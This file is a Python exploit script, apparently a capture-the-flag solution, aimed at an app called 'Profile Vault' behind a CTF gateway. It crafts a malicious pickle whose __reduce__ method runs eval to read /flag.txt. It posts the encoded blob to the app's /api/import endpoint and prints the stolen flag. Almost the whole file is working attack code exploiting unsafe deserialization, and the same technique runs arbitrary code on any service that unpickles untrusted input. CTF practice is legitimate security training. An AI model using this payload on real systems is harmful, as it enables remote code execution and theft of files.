import argparse
import base64
import json
import pickle
from urllib.parse import parse_qsl, urlparse

import requests

DEFAULT_GATEWAY = "gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=<replace-me>"


class Exploit:
    def __reduce__(self):
        expr = (
            '{"flag": __import__("pathlib").Path("/flag.txt").read_text(), '
            '"theme": "light", "language": "en", "timezone": "UTC"}'
        )
        return (eval, (expr,))


def build_blob():
    payload = pickle.dumps(Exploit(), protocol=4)
    return base64.b64encode(payload).decode()


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    token = query.get("fctftoken")
    if not token:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, token


def main():
    parser = argparse.ArgumentParser(description="Exploit unsafe pickle import in Profile Vault.")
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    args = parser.parse_args()

    base_url, token = parse_gateway(args.gateway)

    session = requests.Session()
    session.trust_env = False

    # Prime the session so the gateway sets FCTF_Auth_Token for the routed app.
    bootstrap = session.get(f"{base_url}/?fctftoken={token}", allow_redirects=False, timeout=10)
    if bootstrap.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {bootstrap.status_code}\n{bootstrap.text}"
        )

    response = session.post(
        f"{base_url}/api/import",
        json={"blob": build_blob()},
        timeout=10,
    )
    if not response.ok:
        raise SystemExit(f"Request failed: HTTP {response.status_code}\n{response.text}")

    result = response.json()

    flag = result.get("profile", {}).get("flag")
    if not flag:
        raise SystemExit(f"Exploit ran but no flag was returned:\n{json.dumps(result, indent=2)}")

    print(flag.strip())


if __name__ == "__main__":
    main()
